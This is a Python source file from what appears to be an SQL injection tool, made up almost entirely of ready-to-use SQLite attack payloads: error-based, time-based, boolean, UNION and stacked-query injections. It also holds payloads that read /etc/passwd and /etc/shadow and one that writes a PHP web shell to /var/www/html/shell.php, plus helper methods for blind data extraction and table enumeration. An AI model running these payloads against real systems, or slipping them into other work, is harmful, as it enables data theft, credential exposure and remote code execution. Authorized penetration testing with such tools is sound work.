"""SQLite specific SQL injection payloads."""

from typing import List, Dict


class SQLitePayloads:
    """SQLite-specific SQL injection payloads and techniques."""

    # SQLite-specific error-based payloads
    ERROR_BASED = [
        # ABS function overflow (SQLite 3.8.3+)
        "' AND 1=ABS(-9223372036854775808)-- -",

        # CASE/json error oracle
        "' AND CASE WHEN 1=1 THEN 1 ELSE json('') END-- -",
        "' AND CASE WHEN 1=2 THEN 1 ELSE json('') END-- -",

        # load_extension (if enabled)
        "' AND 1=load_extension('invalid')-- -",

        # MATCH error
        "' AND 1 MATCH 1-- -",

        # Numeric context
        " AND 1=ABS(-9223372036854775808)-- -",
    ]

    # SQLite time-based payloads (heavy queries - no SLEEP function)
    TIME_BASED = [
        # RANDOMBLOB heavy queries
        "' AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
        "' OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
        "' AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))-- -",

        # Numeric context
        " AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
        " OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
        "1 AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",

        # Parentheses variations
        "') AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
        "')) AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",

        # Alternative heavy operations
        "' AND (SELECT COUNT(*) FROM sqlite_master,sqlite_master,sqlite_master)>0-- -",
        "' AND (SELECT COUNT(*) FROM sqlite_master t1,sqlite_master t2,sqlite_master t3,sqlite_master t4)>0-- -",
    ]

    # SQLite boolean-based payloads
    BOOLEAN_BASED = [
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": "' AND 'a'='a'-- -", "false": "' AND 'a'='b'-- -"},
        {"true": " AND 1=1-- -", "false": " AND 1=2-- -"},
        {"true": "' AND LENGTH('a')=1-- -", "false": "' AND LENGTH('a')=2-- -"},
        {"true": "' AND HEX('a')='61'-- -", "false": "' AND HEX('a')='62'-- -"},
        {"true": "' AND TYPEOF(1)='integer'-- -", "false": "' AND TYPEOF(1)='text'-- -"},
        {"true": "' AND (SELECT 1)=1-- -", "false": "' AND (SELECT 1)=2-- -"},

        # Error oracle (json malformed)
        {"true": "' AND CASE WHEN 1=1 THEN 1 ELSE json('') END AND 'a'='a",
         "false": "' AND CASE WHEN 1=2 THEN 1 ELSE json('') END AND 'a'='a"},
    ]

    # SQLite UNION-based payloads
    UNION_BASED = [
        "' UNION SELECT NULL-- -",
        "' UNION SELECT NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
        " UNION SELECT NULL-- -",
        " UNION SELECT NULL,NULL-- -",
        " UNION SELECT NULL,NULL,NULL-- -",
    ]

    # SQLite stacked queries (if supported by application)
    STACKED_QUERIES = [
        "'; SELECT 1-- -",
        "'; SELECT sqlite_version()-- -",
        "; SELECT 1-- -",
    ]

    # SQLite information extraction queries
    INFO_QUERIES = {
        'version': "SELECT sqlite_version()",
        'database': "SELECT database()",
        'tables': "SELECT name FROM sqlite_master WHERE type='table'",
        'schema': "SELECT sql FROM sqlite_master WHERE type='table'",
    }

    # SQLite schema enumeration queries
    SCHEMA_QUERIES = {
        'tables': "SELECT name FROM sqlite_master WHERE type='table'",
        'tables_readable': "SELECT tbl_name FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%'",
        'columns': "SELECT name FROM pragma_table_info('{table}')",
        'table_schema': "SELECT sql FROM sqlite_master WHERE type='table' AND name='{table}'",
        'all_columns': "SELECT name,type FROM pragma_table_info('{table}')",
    }

    # SQLite file read (if extension loaded)
    FILE_PAYLOADS = [
        # readfile extension
        "' UNION SELECT readfile('/etc/passwd')-- -",
        "' UNION SELECT readfile('/etc/shadow')-- -",

        # hex encode output
        "' UNION SELECT HEX(readfile('/etc/passwd'))-- -",
    ]

    # SQLite attach database (file write if writable)
    ATTACH_PAYLOADS = [
        "'; ATTACH DATABASE '/var/www/html/shell.php' AS shell; CREATE TABLE shell.x(y TEXT); INSERT INTO shell.x VALUES('<?php system($_GET[\"c\"]); ?>')-- -",
        "'; ATTACH DATABASE '/tmp/test.db' AS test; CREATE TABLE test.x(y TEXT)-- -",
    ]

    # SQLite comment variations
    COMMENTS = [
        "--",
        "-- -",
        "/**/",
    ]

    # SQLite special functions
    FUNCTIONS = {
        'substring': "SUBSTR(({query}),{pos},{len})",
        'length': "LENGTH(({query}))",
        'ascii': "UNICODE(SUBSTR(({query}),{pos},1))",
        'char': "CHAR({code})",
        'hex': "HEX(({query}))",
        'typeof': "TYPEOF(({query}))",
        'coalesce': "COALESCE(({query}),'default')",
        'ifnull': "IFNULL(({query}),'default')",
        'nullif': "NULLIF(({query}),'')",
        'instr': "INSTR(({query}),'{search}')",
        'replace': "REPLACE(({query}),'{old}','{new}')",
        'trim': "TRIM(({query}))",
        'lower': "LOWER(({query}))",
        'upper': "UPPER(({query}))",
        'abs': "ABS(({query}))",
        'random': "RANDOM()",
        'zeroblob': "ZEROBLOB({size})",
        'randomblob': "RANDOMBLOB({size})",
    }

    @classmethod
    def get_error_payload(cls, query: str, technique: str = 'case_json') -> str:
        """Build error-based extraction payload."""
        templates = {
            'case_json': f"' AND CASE WHEN ({query}) IS NOT NULL THEN 1 ELSE json('') END-- -",
            'abs_overflow': f"' AND ABS(-9223372036854775807-({query}))-- -",
        }
        return templates.get(technique, templates['case_json'])

    @classmethod
    def get_time_payload(cls, condition: str) -> str:
        """Build conditional time-based payload using heavy query."""
        return f"' AND CASE WHEN ({condition}) THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2)))) ELSE 1 END-- -"

    @classmethod
    def get_union_payload(cls, columns: int, position: int, query: str) -> str:
        """Build UNION-based extraction payload."""
        cols = ['NULL'] * columns
        cols[position] = f"({query})"
        return f"' UNION SELECT {','.join(cols)}-- -"

    @classmethod
    def get_blind_extraction_payload(cls, query: str, position: int, char: str) -> str:
        """Build boolean blind extraction payload."""
        return f"' AND SUBSTR(({query}),{position},1)='{char}'-- -"

    @classmethod
    def get_table_list_payload(cls, position: int = 0) -> str:
        """Get payload to enumerate tables."""
        return f"' UNION SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET {position}-- -"

    @classmethod
    def get_column_list_payload(cls, table: str, position: int = 0) -> str:
        """Get payload to enumerate columns."""
        return f"' UNION SELECT name FROM pragma_table_info('{table}') LIMIT 1 OFFSET {position}-- -"
